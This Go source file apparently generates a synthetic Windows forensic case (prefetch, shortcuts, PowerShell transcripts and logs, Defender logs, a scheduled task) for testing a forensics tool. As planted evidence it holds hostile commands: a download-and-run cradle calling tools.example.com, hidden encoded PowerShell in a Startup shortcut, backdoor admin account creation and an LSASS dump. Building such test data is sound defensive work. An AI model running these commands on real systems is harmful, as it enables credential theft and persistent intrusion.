package demo

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"strings"
	"time"

	"github.com/DanDreadless/atropos/internal/artw"
	"github.com/DanDreadless/atropos/internal/evtxw"
)

// ---- prefetch ----

type pfVolume struct {
	created time.Time
	serial  uint32
}

// device is the volume's name as Windows 10 and 11 prefetch files give it:
// its creation FILETIME and serial number.
func (v pfVolume) device() string {
	return fmt.Sprintf(`\VOLUME{%016x-%08x}`, filetime(v.created), v.serial)
}

var (
	icarusC = pfVolume{lateraldemo0().Add(-400 * 24 * time.Hour).Add(9*time.Hour + 12*time.Minute + 33*time.Second), sysSerial}
	srvC    = pfVolume{lateraldemo0().Add(-700 * 24 * time.Hour).Add(14*time.Hour + 2*time.Minute + 7*time.Second), srvSerial}
	stick   = pfVolume{lateraldemo0().Add(-50 * 24 * time.Hour).Add(9 * time.Hour), usbSerial}
)

// prefetch writes an uncompressed Windows 10 (format 30) prefetch file: the
// SCCA header, the file information (metrics, file names, volumes, up to
// eight run times newest first, the run count), the file metrics, the names
// and the volume information. Windows compresses its own; Atropos reads both.
func prefetch(exe string, hash uint32, runs []time.Time, files []string, vols []pfVolume) []byte {
	le := binary.LittleEndian
	const header, info, metric, volEntry = 84, 224, 32, 96
	b := make([]byte, header+info)
	le.PutUint32(b[0:], 30)
	copy(b[4:], "SCCA")
	le.PutUint32(b[8:], 0x11)
	copy(b[16:76], wide(strings.ToUpper(exe)))
	le.PutUint32(b[76:], hash)
	metricsAt := len(b)
	b = append(b, make([]byte, metric*len(files))...)
	namesAt := len(b)
	for i, f := range files {
		m := b[metricsAt+i*metric:]
		le.PutUint32(m[12:], uint32(len(b)-namesAt))
		le.PutUint32(m[16:], uint32(len([]rune(f))))
		b = append(b, wideZ(f)...)
	}
	namesSize := len(b) - namesAt
	for len(b)%8 != 0 {
		b = append(b, 0)
	}
	volAt := len(b)
	block := make([]byte, volEntry*len(vols))
	for i, v := range vols {
		e := block[i*volEntry:]
		le.PutUint32(e[0:], uint32(len(block)))
		le.PutUint32(e[4:], uint32(len(v.device())))
		le.PutUint64(e[8:], filetime(v.created))
		le.PutUint32(e[16:], v.serial)
		block = append(block, wideZ(v.device())...)
	}
	b = append(b, block...)
	// The program's own path (Windows 10 and later), one of the files it
	// loaded: its offset from the file's start, and its size in bytes plus 4.
	exePath, exeSize := 0, 0
	for _, f := range files {
		if strings.HasSuffix(f, `\`+strings.ToUpper(exe)) {
			exePath, exeSize = len(b), len(wide(f))+4
			b = append(b, wideZ(f)...)
			break
		}
	}
	fi := b[header:]
	le.PutUint32(fi[128:], uint32(exePath))
	le.PutUint32(fi[132:], uint32(exeSize))
	le.PutUint32(fi[0:], uint32(metricsAt))
	le.PutUint32(fi[4:], uint32(len(files)))
	le.PutUint32(fi[16:], uint32(namesAt))
	le.PutUint32(fi[20:], uint32(namesSize))
	le.PutUint32(fi[24:], uint32(volAt))
	le.PutUint32(fi[28:], uint32(len(vols)))
	le.PutUint32(fi[32:], uint32(len(block)))
	for i, t := range runs {
		le.PutUint64(fi[44+8*i:], filetime(t))
	}
	le.PutUint32(fi[124:], uint32(len(runs)))
	le.PutUint32(b[12:], uint32(len(b)))
	return b
}

// ---- shortcuts ----

// shortcut is a shell link to a local path with a working directory and
// arguments. A zero t gives a link with no times, as a program that makes
// its own shortcuts may write it.
func shortcut(target, workDir, args string, t time.Time) []byte {
	le := binary.LittleEndian
	b := make([]byte, 76)
	le.PutUint32(b[0:], 0x4C)
	copy(b[4:], []byte{0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46})
	le.PutUint32(b[20:], 0x2|0x10|0x20|0x80) // LinkInfo, working dir, arguments, unicode
	le.PutUint32(b[24:], 0x20)
	if !t.IsZero() {
		for _, o := range []int{28, 36, 44} {
			le.PutUint64(b[o:], filetime(t))
		}
	}
	li := make([]byte, 28)
	le.PutUint32(li[4:], 28)
	vol := make([]byte, 16)
	le.PutUint32(vol[0:], 17)
	le.PutUint32(vol[4:], 3)
	le.PutUint32(vol[8:], sysSerial)
	le.PutUint32(vol[12:], 16)
	vol = append(vol, 0)
	le.PutUint32(li[8:], 1)
	le.PutUint32(li[12:], 28)
	le.PutUint32(li[16:], uint32(28+len(vol)))
	li = append(li, vol...)
	li = append(li, target+"\x00"...)
	le.PutUint32(li[24:], uint32(len(li)-1))
	le.PutUint32(li[0:], uint32(len(li)))
	b = append(b, li...)
	for _, s := range []string{workDir, args} {
		w := wide(s)
		b = le.AppendUint16(b, uint16(len(w)/2))
		b = append(b, w...)
	}
	return le.AppendUint32(b, 0)
}

// ---- text ----

func crlf(lines ...string) []byte { return []byte(strings.Join(lines, "\r\n") + "\r\n") }

func utf16File(s string) []byte {
	return append([]byte{0xFF, 0xFE}, wide(s)...)
}

func stamp14(t time.Time) string { return t.Format("20060102150405") }

func transcript() []byte {
	cmd := func(t time.Time, prompt string, output ...string) []string {
		l := []string{"**********************", "Command start time: " + stamp14(t), "**********************", `PS C:\Users\icarus> ` + prompt}
		return append(l, output...)
	}
	lines := []string{
		"**********************",
		"Windows PowerShell transcript start",
		"Start time: " + stamp14(icarus("10:49:02")),
		`Username: OLYMPUS\icarus`,
		`RunAs User: OLYMPUS\icarus`,
		"Configuration Name: ",
		"Machine: WS-ICARUS (Microsoft Windows NT 10.0.26100.0)",
		`Host Application: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
		"Process ID: 6120",
		"PSVersion: 5.1.26100.2161",
		"PSEdition: Desktop",
		"**********************",
		`Transcript started, output file is C:\Users\icarus\Documents\PowerShell_transcript.WS-ICARUS.Qx7kP2aV.20261120105202.txt`,
	}
	lines = append(lines, cmd(icarus("10:49:05"), "whoami /priv", "", "PRIVILEGES INFORMATION", "----------------------", "SeShutdownPrivilege           Shut down the system         Disabled")...)
	lines = append(lines, cmd(icarus("10:49:40"), "Get-LocalGroupMember Administrators", "", "ObjectClass Name                 PrincipalSource", "User        WS-ICARUS\\Administrator Local", "User        WS-ICARUS\\prometheus       Local")...)
	lines = append(lines, cmd(icarus("10:50:01"), "Invoke-Command -ComputerName SRV-DELPHI -ScriptBlock { hostname }", "SRV-DELPHI")...)
	lines = append(lines, cmd(icarus("10:51:04"), "powershell -nop -w hidden -enc "+encoded)...)
	lines = append(lines, cmd(icarus("10:52:20"), "Stop-Transcript")...)
	lines = append(lines, "**********************", "Windows PowerShell transcript end", "End time: "+stamp14(icarus("10:52:20")), "**********************")
	return crlf(lines...)
}

func history() []byte {
	return crlf(
		"Get-ChildItem C:\\Users\\icarus\\Downloads",
		"net user prometheus Spring2026! /add",
		"net localgroup administrators prometheus /add",
		"whoami /priv",
		"Get-LocalGroupMember Administrators",
		"Invoke-Command -ComputerName SRV-DELPHI -ScriptBlock { hostname }",
		"powershell -nop -w hidden -enc "+encoded,
		"Stop-Transcript",
	)
}

func mplog() []byte {
	l := func(t time.Time, rest string) string { return t.Format("2006-01-02T15:04:05.000") + " " + rest }
	return utf16File(strings.Join([]string{
		l(icarus("08:40:00").Add(120*time.Millisecond), "[RTP] Setting real-time protection state, hr=0x0"),
		l(icarus("08:47:05").Add(512*time.Millisecond), `Engine:Setting original file name "mimi.zip" for "c:\users\icarus\downloads\mimi.zip", hr=0x0`),
		l(icarus("08:47:06").Add(3*time.Millisecond), `DETECTIONEVENT MPSOURCE_REALTIME HackTool:Win64/Mikatz!dha file:C:\Users\icarus\Downloads\mimi.zip;`),
		l(icarus("08:47:07").Add(250*time.Millisecond), `DETECTION_CLEANEVENT MPSOURCE_REALTIME MP_THREAT_ACTION_QUARANTINE 0x00000000 HackTool:Win64/Mikatz!dha file:C:\Users\icarus\Downloads\mimi.zip;`),
		l(icarus("10:51:05").Add(100*time.Millisecond), `Engine:command line reported as lowfi: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe(powershell.exe -nop -w hidden -enc `+encoded+`)`),
		l(icarus("10:52:00"), "[Cloud] End of cloud report"),
	}, "\r\n") + "\r\n")
}

// recycled is a Windows 10 Recycle Bin $I record (version 2).
func recycled(path string, size uint64, deleted time.Time) []byte {
	le := binary.LittleEndian
	b := le.AppendUint64(nil, 2)
	b = le.AppendUint64(b, size)
	b = le.AppendUint64(b, filetime(deleted))
	w := wideZ(path)
	b = le.AppendUint32(b, uint32(len(w)/2))
	return append(b, w...)
}

// ---- a PowerShell log with older records in its unused space ----

// powershellLog is icarus's PowerShell Operational log after it was cleared
// at 12:14: one live record, and in the space after it the script blocks
// logged before, not yet written over.
func powershellLog() ([]byte, error) {
	block := func(t time.Time, text string, id string) evtxw.Record {
		return evtxw.Record{
			Provider: "Microsoft-Windows-PowerShell", ProviderGUID: "{A0C1853B-5C40-4B15-8766-3CF1C58F985A}", EventID: 4104, Version: 1, Level: 5, Task: 2,
			Time: t, ProcessID: 6120, ThreadID: 6344, Channel: "Microsoft-Windows-PowerShell/Operational", Computer: "WS-ICARUS.olympus.example",
			UserSID: "S-1-5-21-1004336348-1177238915-682003330-1104",
			Data: []evtxw.KV{{Name: "MessageNumber", Value: uint32(1)}, {Name: "MessageTotal", Value: uint32(1)},
				{Name: "ScriptBlockText", Value: text}, {Name: "ScriptBlockId", Value: id}, {Name: "Path", Value: ""}},
		}
	}
	recs := []evtxw.Record{
		block(icarus("12:16:40"), "Get-Date", "8d7c3f2a-1b4e-4c5d-9e6f-7a8b9c0d1e2f"),
		block(icarus("10:51:05"), "IEX (New-Object Net.WebClient).DownloadString('https://tools.example.com/u.ps1')", "1f2e3d4c-5b6a-4978-8a9b-0c1d2e3f4a5b"),
		block(icarus("10:51:07"), "function Invoke-Updater { Start-Process -WindowStyle Hidden C:\\Users\\icarus\\AppData\\Local\\Temp\\upd.exe }", "2a3b4c5d-6e7f-4809-9a1b-2c3d4e5f6a7b"),
		block(icarus("10:51:09"), "Invoke-Updater; Remove-Item C:\\Users\\icarus\\AppData\\Local\\Temp\\u.ps1", "3b4c5d6e-7f80-491a-8b2c-3d4e5f6a7b8c"),
	}
	var buf bytes.Buffer
	if err := evtxw.Write(&buf, recs); err != nil {
		return nil, err
	}
	data := buf.Bytes()
	le := binary.LittleEndian
	ch := data[4096 : 4096+0x10000]
	end := 0x200 + int(le.Uint32(ch[0x200+4:]))
	// The chunk now lists only its first record; the rest lie past its
	// free-space offset, as a cleared log leaves them.
	le.PutUint64(ch[16:], 1)
	le.PutUint64(ch[32:], 1)
	le.PutUint32(ch[44:], 0x200)
	le.PutUint32(ch[48:], uint32(end))
	le.PutUint64(data[24:], 2) // the file header's next record number
	return data, nil
}

// ---- each host's files ----

func icarusFiles(dir string) error {
	h := "WS-ICARUS/"
	pf := prefetch("PROCDUMP64.EXE", 0x5B2E7A41, []time.Time{icarus("11:53:40"), icarus("08:46:02")}, []string{
		icarusC.device() + `\WINDOWS\SYSTEM32\NTDLL.DLL`,
		icarusC.device() + `\WINDOWS\SYSTEM32\KERNEL32.DLL`,
		icarusC.device() + `\USERS\ICARUS\DOWNLOADS\PROCDUMP64.EXE`,
		icarusC.device() + `\WINDOWS\SYSTEM32\DBGHELP.DLL`,
		stick.device() + `\TOOLS\LSASS.DMP`,
	}, []pfVolume{icarusC, stick})
	pwsh := prefetch("POWERSHELL.EXE", 0x022A4B57, []time.Time{icarus("10:51:04"), icarus("10:49:01"), icarus("08:31:55")}, []string{
		icarusC.device() + `\WINDOWS\SYSTEM32\NTDLL.DLL`,
		icarusC.device() + `\WINDOWS\SYSTEM32\WINDOWSPOWERSHELL\V1.0\POWERSHELL.EXE`,
		icarusC.device() + `\USERS\ICARUS\APPDATA\LOCAL\TEMP\U.PS1`,
	}, []pfVolume{icarusC})
	pslog, err := powershellLog()
	if err != nil {
		return err
	}
	files := map[string][]byte{
		`Windows/Prefetch/PROCDUMP64.EXE-5B2E7A41.pf`:                               pf,
		`Windows/Prefetch/POWERSHELL.EXE-022A4B57.pf`:                               pwsh,
		`Users/icarus/AppData/Roaming/Microsoft/Windows/Recent/Q3 results.xlsx.lnk`: artw.Shortcut(`\\SRV-DELPHI\Finance\Q3 results.xlsx`, icarus("11:50:20")),
		`Users/icarus/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/Updater.lnk`: shortcut(
			`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `C:\Users\icarus`, "-nop -w hidden -enc "+encoded, time.Time{}),
		`Users/icarus/Documents/PowerShell_transcript.WS-ICARUS.Qx7kP2aV.20261120104902.txt`:                                    transcript(),
		`Users/icarus/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt`:                          history(),
		`Windows/System32/winevt/Logs/Microsoft-Windows-PowerShell%4Operational.evtx`:                                           pslog,
		`ProgramData/Microsoft/Windows Defender/Support/MPLog-20261015-090112.log`:                                              mplog(),
		`ProgramData/Microsoft/Windows Defender/Scans/History/Service/DetectionHistory/02/7D2E4A19-5C3B-4F8A-9E1D-2C3B4A596877`: detectionRecord(),
		`$MFT`:                           mft(),
		`Windows/System32/sru/SRUDB.dat`: srumDB(),
		`$Extend/$UsnJrnl%3A$J`:          usnJournal(),
		`Users/icarus/Downloads/procdump64.exe.Zone.Identifier`:                        []byte("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://tools.example.com/downloads/\r\nHostUrl=https://tools.example.com/downloads/procdump64.exe\r\n"),
		`$Recycle.Bin/` + fmt.Sprintf("%s-%d", domainSID, icarusRID) + `/$IR8Q2ZK.exe`: recycled(`C:\Users\icarus\Downloads\procdump64.exe`, 431232, icarus("12:02:10")),
	}
	for rel, data := range files {
		if err := put(dir, h+rel, data); err != nil {
			return err
		}
	}
	return nil
}

func serverFiles(dir string) error {
	pf := prefetch("SVCUPD.EXE", 0x3A1F2C4D, []time.Time{at("12:21:50")}, []string{
		srvC.device() + `\WINDOWS\SYSTEM32\NTDLL.DLL`,
		srvC.device() + `\WINDOWS\TEMP\SVCUPD.EXE`,
		stick.device() + `\TOOLS\SVCUPD.EXE`,
	}, []pfVolume{srvC, stick})
	return put(dir, "SRV-DELPHI/Windows/Prefetch/SVCUPD.EXE-3A1F2C4D.pf", pf)
}

func dcFiles(dir string) error {
	task := strings.Join([]string{
		`<?xml version="1.0" encoding="UTF-16"?>`,
		`<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">`,
		`  <RegistrationInfo>`,
		`    <Date>2026-11-20T11:20:31</Date>`,
		`    <Author>OLYMPUS\svc_hermes</Author>`,
		`    <URI>\Cleanup</URI>`,
		`  </RegistrationInfo>`,
		`  <Triggers>`,
		`    <TimeTrigger>`,
		`      <StartBoundary>2026-11-20T23:00:00</StartBoundary>`,
		`      <Enabled>true</Enabled>`,
		`    </TimeTrigger>`,
		`  </Triggers>`,
		`  <Principals>`,
		`    <Principal id="Author">`,
		`      <UserId>S-1-5-18</UserId>`,
		`      <RunLevel>HighestAvailable</RunLevel>`,
		`    </Principal>`,
		`  </Principals>`,
		`  <Actions Context="Author">`,
		`    <Exec>`,
		`      <Command>C:\Windows\Temp\cleanup.bat</Command>`,
		`    </Exec>`,
		`  </Actions>`,
		`</Task>`,
	}, "\r\n") + "\r\n"
	return put(dir, "DC-OLYMPUS/Windows/System32/Tasks/Cleanup", utf16File(task))
}

func lateraldemo0() time.Time { return at("00:00:00") }
